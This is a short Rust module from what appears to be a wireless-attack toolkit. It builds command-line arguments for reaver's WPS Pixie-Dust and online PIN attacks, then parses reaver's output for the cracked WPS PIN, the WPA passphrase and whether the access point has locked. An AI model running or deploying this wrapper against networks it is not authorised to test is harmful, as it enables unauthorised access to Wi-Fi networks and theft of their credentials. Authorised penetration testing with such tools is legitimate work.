//! reaver wrapper: build argv and scrape the result.

use crate::tools::cap;
use crate::wps::{Method, Outcome, WpsConfig};

/// Build reaver argv for one method.
pub fn argv(cfg: &WpsConfig, method: Method) -> Vec<String> {
    let mut a = vec![
        "-i".into(),
        cfg.iface.clone(),
        "-b".into(),
        cfg.bssid.clone(),
        "-vv".into(),
    ];
    if let Some(ch) = cfg.channel {
        a.push("-c".into());
        a.push(ch.to_string());
    }
    match method {
        Method::Pixie => a.push("-K".into()),
        Method::OnlinePin => {
            if let Some(pin) = &cfg.pin {
                a.push("-p".into());
                a.push(pin.clone());
            }
        }
    }
    a
}

/// Scrape reaver's output for the PIN, PSK, SSID and lock state.
pub fn parse(output: &str) -> Outcome {
    let pin = cap(output, r"WPS PIN: '([0-9]+)'");
    let psk = cap(output, r"WPA PSK: '([^']*)'");
    let essid = cap(output, r"AP SSID: '([^']*)'");
    let locked = output.contains("rate limiting")
        || output.contains("AP is locked")
        || output.contains("ap_setup_locked");
    let success = pin.is_some();
    Outcome {
        essid,
        pin,
        psk,
        locked,
        success,
        ..Default::default()
    }
}
